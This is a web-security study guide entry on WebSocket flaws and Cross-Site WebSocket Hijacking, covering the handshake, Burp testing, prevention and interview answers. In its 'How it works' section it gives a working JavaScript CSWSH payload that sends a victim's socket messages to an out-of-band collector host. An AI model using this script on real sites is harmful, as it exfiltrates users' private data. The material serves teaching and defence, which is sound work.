<!-- status: done -->
## WEB-CLI-05 · WebSocket Vulnerabilities & CSWSH {#web-cli-05}


> **Level** Advanced · **Prereqs** [Same-Origin](#web-fnd-02) · **Goal** hijack a WebSocket handshake (CSWSH).  
> **🔧 Payload bank** [WebSocket Security](#web-hunt-59)

### At a glance
**Definition:** WebSockets give full-duplex, bidirectional communication over one TCP connection after an HTTP handshake. They carry the same input bugs as HTTP (XSS, SQLi, XXE) **plus Cross-Site WebSocket Hijacking (CSWSH)** — a CSRF on the handshake.
**Think of it like:** CSRF for an open phone line — the attacker's site opens a live line to the real server *as you*, because the cookie auto-attaches and the SOP doesn't guard sockets.
**Maps to:** the open line = the WebSocket · "as you" = the cookie the browser auto-sends on the handshake, which the server fails to Origin-check.
**Placement:** OWASP **2025 A01/A05** · **CWE-346** (origin validation). Diagram: `cswsh_flow.svg`.

### How it works
**WebSockets vs HTTP:** stateful vs stateless; full-duplex vs half-duplex; server push is a core feature. Schemes **`ws://`** (plain) and **`wss://`** (TLS). The handshake upgrades an HTTP request (`Upgrade: websocket`, `Sec-WebSocket-Key`) to `101 Switching Protocols`.

**CSWSH:** if the handshake relies solely on cookies and does **not validate the `Origin` header**, a malicious site can open an authenticated socket as the victim and exfiltrate messages:
```javascript
var ws = new WebSocket('wss://vulnerable-site/chat');
ws.onopen = function(){ ws.send('READY'); };
ws.onmessage = function(e){ fetch('https://<id>.oastify.com', {method:'POST', mode:'no-cors', body:e.data}); };
```
**Why it works (two facts combine):** the browser auto-sends the cookie on the handshake, and the SOP does **not** protect WebSockets — so only the server checking the `Origin` can stop a cross-site connection.

### Impact
Read the victim's messages/data and send actions on their behalf over the live line; plus classic injection (XSS/SQLi/XXE) carried in messages. Confidentiality/Integrity/Availability vary with context.

### Where to look
Chat, live updates, notifications — any `ws://`/`wss://` endpoint; check whether the handshake validates `Origin`.

### How to find it
**Burp — manipulating messages:** Proxy → WebSocket history → send a message to Repeater → modify → Send (e.g. XSS in a message). **Burp — manipulating handshakes:** clone a connection, amend Host/Port/Use-HTTPS and body, Connect (e.g. perform CSWSH, bypass insecure XSS protection). Check whether the handshake accepts an arbitrary `Origin`.

### Exploitation SOP
Confirm the handshake relies only on cookies with no `Origin` check; host the CSWSH script above on an attacker page; when the victim visits, the socket opens as them and messages are exfiltrated to your OOB server.

**More techniques [PayloadsAllTheThings].**
- **Tamper the messages, not just the handshake** — a WebSocket is a channel for ordinary bugs: intercept frames in Burp (**Repeater → WebSockets**) and inject **SQLi / XSS / command injection / path traversal** into message fields; a chat message rendered to other users is stored XSS over WS.
- **Tooling** — **wsrepl** (interactive WS REPL for fuzzing/replay) and **ws-harness.py** (wrap a WS endpoint so HTTP tools like sqlmap can drive it).
- **CSWSH prerequisites to state in the report** — auth rides on the cookie only, and the server fails to validate `Origin`; fix is an anti-CSRF token in the handshake **and** a strict `Origin` allow-list (and `wss://`).

### Vulnerable vs secure code
```text
❌ handshake authenticated by cookie alone, Origin not checked
✅ validate Origin on the handshake (allow only your site) + authenticate the connection with a token + validate every message + wss://
```

### Prevention
- Use **`wss://`** (TLS).
- **Verify the `Origin` header** on the handshake (the key CSWSH defence).
- Authenticate the connection (don't rely on cookies alone); add a CSRF-style token on the handshake.
- After auth, enforce authorization on socket resources.
- Treat all socket data as **untrusted in both directions** (mitigate SQLi/XSS/XXE).

### Tools, commands & labs
Burp (WebSocket history, Repeater, handshake clone). WebSockets slide deck; `cswsh_flow.svg`; PortSwigger WebSocket labs.

### Interview Q&A
**Q: What is CSWSH?** "It's CSRF for WebSockets. The handshake carries the victim's cookie automatically and the Same-Origin Policy doesn't protect sockets, so an attacker's page can open a live connection to the real server as the victim and read or send messages. The fix is to validate the `Origin` header on the handshake, authenticate the connection with a token, and validate every message."

### Revision box
- WebSockets = full-duplex over `ws://`/`wss://` after an HTTP handshake.
- **CSWSH** = CSRF on the handshake; works because cookie auto-sends + SOP doesn't guard sockets (CWE-346).
- Old bugs (XSS/SQLi/XXE) still apply over the socket.
- Fix: **validate `Origin` + authenticate the connection + validate every message + `wss://`**.

☐ Handshake relies only on cookies (no Origin check)? ☐ Messages accept injection? ☐ Using `wss://`? ☐ Auth + authorization on the socket?

### Common mistakes & conflicts
- Assuming the SOP protects WebSockets (it doesn't).
> ⚠ 2025 research revived CSWSH via WebSocket-reachable GraphQL to bypass preflight-gated CSRF protection, and showed Private Network Access rules don't cover WebSockets — cross-origin sockets can still reach private-IP services.

### Related topics
[WEB-CLI-02 · CSRF](#web-cli-02) · [WEB-FND-02 · Same-Origin Policy](#web-fnd-02) · [WEB-CLI-01 · XSS](#web-cli-01)

### Sources
WebSockets slide deck · cswsh_flow.svg · Web_Security_Complete_Reference.docx (ch.15) · WebAppSec_Masterclass_Progress.md (topic 15) · WebAppSec_Interview_Answer_Sheet.md (Part 9, CSWSH) · [PayloadsAllTheThings] *Web Sockets* (message-field injection, wsrepl, ws-harness.py, CSWSH)
